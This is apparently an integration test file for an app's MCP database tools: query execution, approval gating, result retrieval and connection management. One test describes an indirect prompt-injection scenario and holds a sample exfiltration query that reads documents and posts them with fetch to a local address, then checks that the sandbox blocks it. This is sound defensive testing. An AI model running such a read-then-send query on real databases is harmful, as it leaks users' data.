import { afterAll, afterEach, beforeAll, beforeEach, describe, expect, it } from 'bun:test';
import type { Client } from '@modelcontextprotocol/sdk/client/index.js';
import { toMongoProfileInput } from '@shared/providers/mongodb/mongoProfileInput';
import { activityRows } from '@tests/helpers/app/activityRows';
import { executeQuery, newOperationId, payloadOf, queryArgs } from '@tests/helpers/app/mcpV2';
import { pinCollection } from '@tests/helpers/app/pins';
import { createTestApp, seedConnection, type TestApp } from '@tests/helpers/testApp';
import { MongoClient } from 'mongodb';

const URI = 'mongodb://localhost:27025';
const DB = 'monghoul_mcp_data_test';

/**
 * The MCP tools that touch a SERVER: running a query, reading its result back, syncing the
 * tree, analysing a schema, measuring sizes, and adding or testing a connection.
 *
 * `query_execute` is the one that matters most — it is how an assistant reads a user's data,
 * and it goes down the same executor path a typed query does, tab and all. Its two modes
 * (direct, and held for approval) differ in whether anything runs at all, which is the whole
 * point of the gate and cannot be checked without executing for real.
 */
describe('MCP data tools', () => {
  let app: TestApp;
  let mcp: Client;
  let client: MongoClient;
  let connectionId: string;
  let previousHoldMs: string | undefined;

  beforeAll(async () => {
    client = new MongoClient(URI, { serverSelectionTimeoutMS: 5000 });
    await client.connect();
    await client
      .db(DB)
      .dropDatabase()
      .catch(() => {});
    await client
      .db(DB)
      .collection('orders')
      .insertMany(
        Array.from({ length: 40 }, (_, i) => ({ n: i, tag: i % 2 ? 'odd' : 'even' })) as never[]
      );
    await client.db(DB).collection('orders').createIndex({ n: 1 }, { name: 'n_idx' });

    // The approval hold, shrunk to nothing. The one gated case below would otherwise block for
    // the full 55s window waiting for a human, which is the product's behaviour and not a thing a
    // test should sit through.
    previousHoldMs = process.env['MONGHOUL_MCP_HOLD_MS'];
    process.env['MONGHOUL_MCP_HOLD_MS'] = '20';

    app = await createTestApp('mcp-data-tools');
    // Destructive tools are gated by default, which means `query_execute` creates a tab and waits
    // for the user. Turned off HERE rather than in the harness: every case below is about what a
    // direct execution returns, and a harness that quietly differed from the product default would
    // hide a change to it. The gated case turns it on.
    await app.caller.mcp.updateSettings({
      toolPolicy: { workspace: 'allow', appDelete: 'allow', database: 'allow' }
    });
    mcp = await app.connectMCP();
    connectionId = seedConnection(app, { name: 'data-conn', uri: URI });
  });

  afterAll(async () => {
    if (previousHoldMs === undefined) delete process.env['MONGHOUL_MCP_HOLD_MS'];
    else process.env['MONGHOUL_MCP_HOLD_MS'] = previousHoldMs;
    await app?.cleanup();
    await client
      .db(DB)
      .dropDatabase()
      .catch(() => {});
    await client.close();
  });

  async function call(name: string, args: Record<string, unknown> = {}) {
    const result = (await mcp.callTool({ name, arguments: args })) as {
      content: Array<{ text?: string }>;
      isError?: boolean;
    };
    return { text: result.content[0]?.text ?? '', isError: result.isError === true };
  }

  async function ok(name: string, args: Record<string, unknown> = {}): Promise<string> {
    const { text, isError } = await call(name, args);
    if (isError) throw new Error(`Tool ${name} refused: ${text}`);
    return text;
  }

  async function json<T = any>(name: string, args: Record<string, unknown> = {}): Promise<T> {
    return JSON.parse(await ok(name, args));
  }

  // query_execute

  describe('query_execute', () => {
    const run = (code: string, extra: Partial<Parameters<typeof executeQuery>[1]> = {}) =>
      executeQuery(mcp, { connectionId, dbName: DB, code, ...extra });

    it('runs the query and answers completed with its documents', async () => {
      const { json: answer, isError } = await run("db.collection('orders').find({ tag: 'even' })");

      expect(isError).toBe(false);
      expect(answer.apiVersion).toBe(2);
      expect(answer.state).toBe('completed');
      expect(answer.outcome).toBe('success');
      expect(answer.result.payloadAvailability).toBe('live');
      expect(answer.result.projection.complete).toBe(true);
      const payload = payloadOf(answer);
      expect(payload.value).toHaveLength(20);
      expect(payload.collectionName).toBe('orders');
      expect(payload.executionTimeMs).toBeNumber();
    });

    it('leaves the query behind as a tab the user can see', async () => {
      const { json: answer } = await run("db.collection('orders').countDocuments()", {
        title: 'Counted by the assistant'
      });

      const tab = await app.caller.tab.get({ id: answer.tabId });
      expect(tab?.title).toBe('Counted by the assistant');
      expect((tab as { result?: { value?: unknown } })?.result?.value).toBe(40);
    });

    it('caps the result and says so', async () => {
      const { json: answer } = await run("db.collection('orders').find()", { resultLimit: 5 });

      const payload = payloadOf(answer);
      expect(payload.value).toHaveLength(5);
      expect(payload.hasMore).toBe(true);
      expect(payload.resultLimit).toBe(5);
    });

    it('reports a query that failed, without pretending it succeeded', async () => {
      const { json: answer, isError } = await run('db.collection('); // half-typed

      expect(isError).toBe(true);
      expect(answer.state).toBe('completed');
      expect(answer.outcome).toBe('error');
      expect(payloadOf(answer).error).toBeString();
    });

    it('refuses a connection it does not know, by code', async () => {
      const { json: answer, isError } = await executeQuery(mcp, {
        connectionId: 'nope',
        dbName: DB,
        code: '1'
      });
      expect(isError).toBe(true);
      expect(answer.state).toBe('rejected');
      expect(answer.error.code).toBe('PROFILE_NOT_FOUND');
    });

    it('answers a retry of the same operation with that operation, and runs it once', async () => {
      const operationId = await newOperationId(mcp);
      const code = "db.collection('orders').insertOne({ n: 1000, tag: 'retry' })";
      const tabs = () =>
        (app.sqlite.query('SELECT COUNT(*) AS n FROM tabs').get() as { n: number }).n;
      const first = await run(code, { operationId });
      const opened = tabs();
      const second = await run(code, { operationId });
      // The retry answers with the first run, and opens no second tab.
      expect(tabs()).toBe(opened);
      expect(second.json.tabId).toBe(first.json.tabId);

      expect(first.json.state).toBe('completed');
      expect(second.json.state).toBe('completed');
      expect(second.json.operationId).toBe(operationId);
      expect(await client.db(DB).collection('orders').countDocuments({ tag: 'retry' })).toBe(1);
      await client.db(DB).collection('orders').deleteMany({ tag: 'retry' });

      // Another request under the same ID is a conflict, and runs nothing.
      const other = await run("db.collection('orders').find()", { operationId });
      expect(other.isError).toBe(true);
      expect(other.json.error.code).toBe('REQUEST_CONFLICT');
    });

    it('refuses an operation ID of another form, or with no generation', async () => {
      const { json: answer, isError } = await run('1', { operationId: 'no-generation' });
      expect(isError).toBe(true);
      expect(answer.error.code).toBe('INVALID_OPERATION_ID');
    });

    it('answers accepted at once with waitMs 0, and result_get reads the run later', async () => {
      const { json: answer } = await run(
        "await sleep(300); return db.collection('orders').countDocuments()",
        { waitMs: 0 }
      );
      expect(answer.state).toBe('accepted');

      let read: any;
      for (let i = 0; i < 50; i++) {
        const raw = (await mcp.callTool({
          name: 'result_get',
          arguments: { operationId: answer.operationId }
        })) as { content: Array<{ text?: string }> };
        read = JSON.parse(raw.content[0]?.text ?? '{}');
        if (read.state === undefined) break;
        await new Promise((resolve) => setTimeout(resolve, 50));
      }
      expect(read.payloadAvailability).toBe('live');
      expect(read.result.value).toBe(40);
    });

    it('rejects an unknown argument instead of dropping it', async () => {
      const args = await queryArgs(mcp, { connectionId, dbName: DB, code: '1' });
      const raw = (await mcp.callTool({
        name: 'query_execute',
        arguments: { ...args, dbName: DB }
      })) as { content: Array<{ text?: string }>; isError?: boolean };
      expect(raw.isError).toBe(true);
      expect(raw.content[0]?.text).toContain('Unrecognized key');
    });

    /**
     * The blanket shape of write protection, which is the one a user gets by ticking the box and
     * naming nothing: both lists empty means every destructive operation on the connection is
     * covered. It has to report as `everything` rather than as two empty lists, which would read
     * as "nothing is protected" — the opposite of what it means.
     */
    it('reports a connection protected in full as protecting everything', async () => {
      const locked = seedConnection(app, {
        name: 'locked-for-listing',
        uri: URI,
        writeProtection: { enabled: true }
      });

      type Row = { id: string; writeProtection?: Record<string, unknown> };
      const connections = await json<Row[]>('profile_list');
      const row = connections.find((c) => c.id === locked);

      expect(row?.writeProtection).toMatchObject({ everything: true });
      expect(row?.writeProtection?.['databases']).toBeUndefined();
      expect(row?.writeProtection?.['note']).toContain('approve it in a tab');
      // The connection every other case here uses is unprotected and says nothing.
      expect(connections.find((c) => c.id === connectionId)).not.toHaveProperty('writeProtection');
    });

    /**
     * `skipQueryTabs` — the user has told the app not to leave a tab behind for every query an
     * assistant runs. It is the default `presentation.mode`: headless.
     *
     * The claim worth proving from here is that it removes the TAB and nothing else: the same
     * data comes back, in the same shape, through the same executor, and the workspace is
     * untouched. That it cannot reach a gated call is proven where the gate is
     * (`approvalFlow.integration.test.ts` → a write-protected target).
     */
    describe('with query tabs turned off', () => {
      const countTabs = () =>
        (app.sqlite.query('SELECT COUNT(*) AS n FROM tabs').get() as { n: number }).n;

      beforeEach(async () => {
        await app.caller.mcp.updateSettings({ skipQueryTabs: true });
      });

      afterEach(async () => {
        await app.caller.mcp.updateSettings({ skipQueryTabs: false });
      });

      it('answers with the result and adds nothing to the workspace', async () => {
        const before = countTabs();

        const { json: answer } = await run("db.collection('orders').find().limit(3)", {
          title: 'Would have been a tab'
        });

        expect(answer.state).toBe('completed');
        expect(payloadOf(answer).value).toHaveLength(3);
        expect(payloadOf(answer).collectionName).toBe('orders');
        // No tab: result_get reads the operation itself.
        expect(answer.tabId).toBeUndefined();
        expect(countTabs()).toBe(before);
      });

      it('opens a tab when the call asks for one', async () => {
        const before = countTabs();
        const { json: answer } = await run("db.collection('orders').find().limit(1)", {
          mode: 'tab'
        });
        expect(answer.tabId).toBeString();
        expect(countTabs()).toBe(before + 1);
      });

      it('caps and explains itself the same way a tab run does', async () => {
        const { json: answer } = await run("db.collection('orders').find()", { resultLimit: 5 });

        const payload = payloadOf(answer);
        expect(payload.value).toHaveLength(5);
        expect(payload.hasMore).toBe(true);
        expect(payload.resultLimit).toBe(5);
      });

      it('reports a failure as a failure, and still leaves no tab', async () => {
        const before = countTabs();

        const { json: answer, isError } = await run('db.collection('); // half-typed

        expect(isError).toBe(true);
        expect(answer.outcome).toBe('error');
        expect(countTabs()).toBe(before);
      });

      /**
       * The trail is the surface that replaces the tab, so it has to carry the run. Without the
       * operation-log row a tabless query would leave no record anywhere a user can read.
       */
      it('still writes the run into the operation log, attributed to the AI', async () => {
        await run("db.collection('orders').countDocuments()");

        const logs = await activityRows(app.caller.operationLogs);
        const row = logs.find((entry) => entry.requestPreview?.includes('countDocuments'));
        expect(row?.origin).toBe('mcp');
        expect(row?.state).toBe('success');
      });
    });

    it('refuses a connection it does not know when the query needs approval too', async () => {
      // The connection check runs before the approval branch: otherwise this call would create a
      // tab bound to a connection that does not exist and answer `pending_review`, a false success.
      await app.caller.mcp.updateSettings({
        toolPolicy: { workspace: 'allow', appDelete: 'ask', database: 'ask' }
      });
      try {
        const { json: answer, isError } = await executeQuery(mcp, {
          connectionId: 'nope',
          dbName: DB,
          code: '1'
        });
        expect(isError).toBe(true);
        expect(answer.error.code).toBe('PROFILE_NOT_FOUND');
      } finally {
        await app.caller.mcp.updateSettings({
          toolPolicy: { workspace: 'allow', appDelete: 'allow', database: 'allow' }
        });
      }
    });

    /**
     * The indirect-prompt-injection step, closed at the sandbox.
     *
     * A document whose contents are instructions turns database access into exfiltration only if
     * the same script can open a socket. `origin: 'mcp'` withdraws `fetch`, so a query the
     * assistant wrote and ran with nobody reading it cannot carry what it read to an address it
     * also chose. Asserted end to end rather than on the sandbox object, because the value of
     * this is that the OPTION is actually passed on this path — `buildQuerySandbox.unit.test.ts` owns
     * the substitution itself.
     */
    it('runs an AI-initiated query with no network access', async () => {
      const { json: answer, isError } = await run(
        // A plausible exfiltration: read the collection, then post it somewhere.
        "const docs = await db.collection('orders').find().limit(1).toArray(); return await fetch('http://127.0.0.1:1/' + JSON.stringify(docs));"
      );

      expect(isError).toBe(true);
      expect(answer.outcome).toBe('error');
      const error = payloadOf(answer).error as string;
      // Names a ROUTE the user can take, rather than a ReferenceError or a setting.
      // `mcpCopyDrift.unit.test.ts` reads the string itself, and this case checks the property that
      // survives whatever it is called next.
      expect(error).toContain('workspace_open');
      expect(error).toMatch(/ask the user to run it/i);
      expect(error).not.toMatch(/review mode/i);
    });

    /**
     * The approval gate is the safety valve: the assistant may WRITE a query into the app but not
     * run it. The document count either side of the call is the assertion that matters.
     * `approvalFlow.integration.test.ts` owns the decision half; this is the "nothing ran" half.
     */
    it('creates a tab without executing when the query needs approval', async () => {
      await app.caller.mcp.updateSettings({
        toolPolicy: { workspace: 'allow', appDelete: 'ask', database: 'ask' }
      });
      const reviewClient = await app.connectMCP();
      const before = await client.db(DB).collection('orders').countDocuments();

      const { json: answer } = await executeQuery(reviewClient, {
        connectionId,
        dbName: DB,
        code: "db.collection('orders').deleteMany({})"
      });

      expect(answer.state).toBe('review-required');
      expect(answer.approvalId).toBeString();
      expect(answer.operationId).toBeString();
      expect(await client.db(DB).collection('orders').countDocuments()).toBe(before);
      const tab = await app.caller.tab.get({ id: answer.tabId });
      expect(tab?.title).toBe('MCP Query (Review)');
      expect((tab as { result?: unknown })?.result).toBeUndefined();

      await app.caller.mcp.resolveApproval({
        approvalId: answer.approvalId,
        decision: 'rejected'
      });
      await app.caller.mcp.updateSettings({
        toolPolicy: { workspace: 'allow', appDelete: 'allow', database: 'allow' }
      });
    });
  });

  describe('result_get', () => {
    it("reads an operation's result by its ID", async () => {
      const { json: executed } = await executeQuery(mcp, {
        connectionId,
        dbName: DB,
        code: "db.collection('orders').find({ n: 1 })"
      });

      const envelope = await json('result_get', { operationId: executed.operationId });

      expect(envelope.apiVersion).toBe(2);
      expect(envelope.operationId).toBe(executed.operationId);
      expect(envelope.providerId).toBe('mongodb');
      expect(envelope.result.value).toHaveLength(1);
      expect(envelope.result.collectionName).toBe('orders');
    });

    it("reads a tab's latest run through tab_get's latestOperationId", async () => {
      const { json: executed } = await executeQuery(mcp, {
        connectionId,
        dbName: DB,
        code: "db.collection('orders').find({ n: 2 })"
      });
      const tab = await json('tab_get', { tabId: executed.tabId });
      expect(tab.latestOperationId).toBe(executed.operationId);

      const envelope = await json('result_get', { operationId: tab.latestOperationId });
      expect(envelope.result.value).toHaveLength(1);
    });

    /**
     * The bounded wait: a call whose wait ends in time answers with the payload that `result_get`
     * gives for the same operation.
     */
    it('a bounded wait that ends in time answers the envelope result_get gives', async () => {
      const { json: answer, isError } = await executeQuery(mcp, {
        connectionId,
        dbName: DB,
        // Slow enough that the call waits for the run, and well inside the wait.
        code: "await sleep(300); return db.collection('orders').find({ n: { $lt: 3 } })",
        waitMs: 20_000
      });
      expect(isError).toBe(false);
      expect(answer.state).toBe('completed');
      expect(payloadOf(answer).value).toHaveLength(3);

      const envelope = await json('result_get', { operationId: answer.operationId });

      expect(envelope.operationId).toBe(answer.operationId);
      expect(answer.result).toEqual(envelope);
    });

    /**
     * `workspace_get`: each query tab carries the operation of its latest run, a run the user
     * started included, and `result_get` reads that run.
     */
    it("workspace_get gives each run tab's latestOperationId, and result_get reads it", async () => {
      const suffix = Math.random().toString(36).slice(2, 8);
      const tab = await app.caller.tab.addQuery({
        connectionId,
        dbName: DB,
        code: "db.collection('orders').find({ n: 4 })",
        title: 'A user run',
        panelId: app.defaultPanelId
      });
      const userRun = `mc12-user-run-${suffix}`;
      await app.caller.tab.execute({ id: tab.id, operationId: userRun });
      const { json: assistantRun } = await executeQuery(mcp, {
        connectionId,
        dbName: DB,
        code: "db.collection('orders').find({ n: 5 })",
        mode: 'tab'
      });

      const workspace = await json('workspace_get');
      expect(workspace.tabs[tab.id].latestOperationId).toBe(userRun);
      expect(workspace.tabs[assistantRun.tabId].latestOperationId).toBe(assistantRun.operationId);
      const envelope = await json('result_get', { operationId: userRun });
      expect(envelope.result.value).toEqual([expect.objectContaining({ n: 4 })]);

      // A second run of the tab moves its latestOperationId to that run.
      const rerun = `mc12-user-rerun-${suffix}`;
      await app.caller.tab.execute({ id: tab.id, operationId: rerun });
      expect((await json('workspace_get')).tabs[tab.id].latestOperationId).toBe(rerun);
    });

    it('has no latest operation for a tab that has never run', async () => {
      const tab = await json('workspace_open', {
        connectionId,
        dbName: DB,
        code: "db.collection('orders').find()"
      });

      expect((await json('tab_get', { tabId: tab.id })).latestOperationId).toBeUndefined();
    });

    it('refuses an operation it does not know', async () => {
      const { json: answer, isError } = await (async () => {
        const raw = (await mcp.callTool({
          name: 'result_get',
          arguments: { operationId: 'nope' }
        })) as { content: Array<{ text?: string }>; isError?: boolean };
        return { json: JSON.parse(raw.content[0]?.text ?? '{}'), isError: raw.isError === true };
      })();
      expect(isError).toBe(true);
      expect(answer.error.code).toBe('OPERATION_UNKNOWN');
    });
  });

  // Browsing

  describe('browsing', () => {
    it('syncs databases, collections and indexes in turn', async () => {
      expect((await json('resource_list', { connectionId })).databases).toContain(DB);

      const collections = await json('resource_list', { connectionId, dbName: DB });
      expect(collections.collections).toContain('orders');

      const indexes = await json('mongodb_index_list', {
        connectionId,
        dbName: DB,
        collectionName: 'orders'
      });
      expect(JSON.stringify(indexes)).toContain('n_idx');
    });

    /**
     * `resource_list` answers the server's own names. The app's sidebar has a folder, a favorite
     * and a pin, and none of them, nor a group or status row, is in the answer.
     */
    it('resource_list answers the server lists, with no virtual group or status row', async () => {
      const fixture = `monghoul_mc02_${Math.random().toString(36).slice(2, 8)}`;
      const virtualNames = ['Favorites', 'Pinned', 'Folders', 'Virtual folder', 'Virtual favorite'];
      await client
        .db(fixture)
        .collection('alpha')
        .insertOne({ n: 1 } as never);
      await client.db(fixture).createCollection('beta');
      await client.db(fixture).createCollection('alpha_view', { viewOn: 'alpha', pipeline: [] });
      const folder = await app.caller.sidebarTree.createFolder({
        section: 'connections',
        name: 'Virtual folder'
      });
      const favorite = await app.caller.favoriteQueries.add({
        name: 'Virtual favorite',
        connectionId,
        dbName: fixture,
        code: "db.collection('alpha').find()"
      });
      const pin = await pinCollection(app, {
        connectionId,
        dbName: fixture,
        collectionName: 'alpha'
      });
      const serverDatabases = async () =>
        (await client.db().admin().listDatabases({ nameOnly: true })).databases.map((d) => d.name);
      try {
        // Other suites can add or drop a database between the reads, so the case reads the
        // server before and after the call.
        const before = await serverDatabases();
        const databases = await json('resource_list', { connectionId });
        const after = await serverDatabases();

        expect(Object.keys(databases)).toEqual(['databases']);
        // Nothing made up: the server reported each listed name.
        for (const name of databases.databases as string[]) {
          expect(before.includes(name) || after.includes(name)).toBe(true);
        }
        // Nothing left out: a database on both reads is listed.
        for (const name of before.filter((name) => after.includes(name))) {
          expect(databases.databases).toContain(name);
        }
        expect(new Set(databases.databases).size).toBe(databases.databases.length);
        expect(databases.databases).toContain(fixture);

        const collections = await json('resource_list', { connectionId, dbName: fixture });
        const serverCollections = (
          await client.db(fixture).listCollections({}, { nameOnly: true }).toArray()
        ).map((c) => c.name);

        expect(Object.keys(collections).sort()).toEqual(['collections', 'database']);
        expect(collections.database).toBe(fixture);
        expect([...collections.collections].sort()).toEqual(serverCollections.sort());
        for (const name of virtualNames) {
          expect(databases.databases).not.toContain(name);
          expect(collections.collections).not.toContain(name);
        }
      } finally {
        await app.caller.providerCatalog.unpin({ pinId: pin.pinId });
        await app.caller.favoriteQueries.remove({ id: favorite.id });
        await app.caller.sidebarTree.removeNode({ id: folder.id });
        await client
          .db(fixture)
          .dropDatabase()
          .catch(() => {});
      }
    });

    it('answers what it listed after an endpoint edit hid the old lists', async () => {
      await ok('resource_list', { connectionId });
      await ok('resource_list', { connectionId, dbName: DB });
      // Another spelling of the same server: the identity changes, so every list is unverified.
      const profile = (await app.runtime.connectionService.getById(connectionId))!;
      await app.runtime.profileService.edit({
        ...profile,
        uri: URI.replace('localhost', '127.0.0.1')
      });
      expect(await app.runtime.connectionService.getCollections(connectionId, DB)).toEqual([]);

      const collections = await json('resource_list', { connectionId, dbName: DB });
      expect(collections.collections).toContain('orders');
      const indexes = await json('mongodb_index_list', {
        connectionId,
        dbName: DB,
        collectionName: 'orders'
      });
      expect(JSON.stringify(indexes)).toContain('n_idx');
      // Put the profile back for the other cases.
      const edited = (await app.runtime.connectionService.getById(connectionId))!;
      await app.runtime.profileService.edit({ ...edited, uri: URI });
    });

    it('refuses a connection it does not know, by code', async () => {
      for (const [tool, args] of [
        ['resource_list', { connectionId: 'nope' }],
        ['resource_list', { connectionId: 'nope', dbName: DB }],
        ['mongodb_index_list', { connectionId: 'nope', dbName: DB, collectionName: 'orders' }]
      ] as const) {
        const { text, isError } = await call(tool, args);
        expect(isError).toBe(true);
        expect(JSON.parse(text).code).toBe('PROFILE_NOT_FOUND');
      }
    });

    it('describes a collection from the cached tree, and calls no server', async () => {
      await ok('resource_list', { connectionId, dbName: DB });
      const described = await json('resource_describe', {
        connectionId,
        dbName: DB,
        collectionName: 'orders'
      });
      expect(described).toMatchObject({
        kind: 'collection',
        providerId: 'mongodb',
        database: DB,
        collection: 'orders',
        cached: true,
        collectionType: 'collection'
      });
      expect(described.capabilities).toContain('catalog');
      const missing = await json('resource_describe', {
        connectionId,
        dbName: DB,
        collectionName: 'never-listed'
      });
      expect(missing.cached).toBe(false);
    });
  });

  // Schema and stats

  describe('schema and stats', () => {
    it('analyses a schema and reports its fields', async () => {
      await ok('resource_list', { connectionId });
      await ok('resource_list', { connectionId, dbName: DB });

      const schema = await json('mongodb_schema_analyze', {
        connectionId,
        dbName: DB,
        collectionName: 'orders',
        sampleSize: 40
      });

      expect(schema.fields.map((f: { name: string }) => f.name).sort()).toEqual([
        '_id',
        'n',
        'tag'
      ]);
    });

    it('measures a database and a collection', async () => {
      await ok('resource_list', { connectionId });

      const dbSize = await json('mongodb_database_stats', { connectionId, dbName: DB });
      expect(dbSize.dataSize).toBeGreaterThan(0);

      await ok('resource_list', { connectionId, dbName: DB });
      const stats = await json('mongodb_collection_stats', {
        connectionId,
        dbName: DB,
        collectionName: 'orders'
      });
      expect(stats.documentCount).toBe(40);
      expect(stats.indexCount).toBe(2);
    });

    it('refuses a connection it does not know, on all three', async () => {
      for (const [tool, args] of [
        ['mongodb_schema_analyze', { connectionId: 'nope', dbName: DB, collectionName: 'orders' }],
        ['mongodb_database_stats', { connectionId: 'nope', dbName: DB }],
        ['mongodb_collection_stats', { connectionId: 'nope', dbName: DB, collectionName: 'orders' }]
      ] as const) {
        const { text, isError } = await call(tool, args);
        expect(isError).toBe(true);
        expect(JSON.parse(text).code).toBe('PROFILE_NOT_FOUND');
      }
    });
  });

  // Connections

  describe('connections', () => {
    it('lists the connections the app holds', async () => {
      const listed = await json('profile_list');

      expect(listed.map((c: { name: string }) => c.name)).toContain('data-conn');
      // No URI in the listing — it can carry a password.
      expect(listed[0].uri).toBeUndefined();
    });

    it('tests a connection that works, and one that does not', async () => {
      expect(await ok('profile_test', { uri: URI, name: 'probe' })).toBe('Connection successful');

      const bad = await call('profile_test', {
        uri: 'mongodb://127.0.0.1:1/',
        name: 'bad probe'
      });
      expect(bad.isError).toBe(true);
      expect(bad.text).toStartWith('Connection failed:');
    });

    it('adds a connection, refuses a duplicate name, and deletes it again', async () => {
      const added = await json('profile_create', {
        profile: toMongoProfileInput({ name: 'added-by-mcp', uri: URI, color: '#ff0000' })
      });
      expect(added).toEqual({ id: expect.any(String), name: 'added-by-mcp', color: '#ff0000' });
      expect((await app.profiles()).map((c) => c.name)).toContain('added-by-mcp');

      const duplicate = await call('profile_create', {
        profile: toMongoProfileInput({ name: 'added-by-mcp', uri: URI })
      });
      expect(duplicate.isError).toBe(true);
      expect(duplicate.text).toBe('Connection "added-by-mcp" already exists');

      expect(await ok('profile_delete', { connectionId: added.id })).toBe('Connection deleted');
      expect((await app.profiles()).map((c) => c.name)).not.toContain('added-by-mcp');
    });

    it('moves the saved queries of a deleted connection to another one', async () => {
      const doomed = seedConnection(app, { name: 'moved-from', uri: URI });
      const target = seedConnection(app, { name: 'moved-to', uri: URI });
      const saved = await json('favorite_save', {
        name: 'kept query',
        connectionId: doomed,
        dbName: DB,
        code: "db.collection('orders').find()"
      });

      expect(
        await ok('profile_delete', { connectionId: doomed, favorites: { moveTo: target } })
      ).toBe('Connection deleted');
      const favorite = (await app.caller.favoriteQueries.getAll()).find((f) => f.id === saved.id);
      expect(favorite?.connectionId).toBe(target);

      // A move to the connection being deleted is refused, and deletes nothing.
      const again = seedConnection(app, { name: 'moved-again', uri: URI });
      const refused = await call('profile_delete', {
        connectionId: again,
        favorites: { moveTo: again }
      });
      expect(refused.isError).toBe(true);
      expect((await app.profiles()).map((c) => c.id)).toContain(again);
    });

    /**
     * It had no existence check where its tRPC twin calls `requireConnection`, so a typo'd id
     * came back as "Connection deleted" — indistinguishable, in the reply, from having deleted
     * the connection the assistant meant (fixed 2026-08-19).
     */
    it('reports a connection id that does not exist as an error', async () => {
      const before = (await app.profiles()).length;

      const { text, isError } = await call('profile_delete', { connectionId: 'nope' });

      expect(isError).toBe(true);
      expect(JSON.parse(text)).toMatchObject({
        code: 'PROFILE_NOT_FOUND',
        message: 'Connection nope not found'
      });
      expect(await app.profiles()).toHaveLength(before);
    });

    it('reports a standalone server as having no replica set', async () => {
      const { text } = await call('mongodb_replica_status', { connectionId });
      expect(text).toContain('null');
    });
  });
});
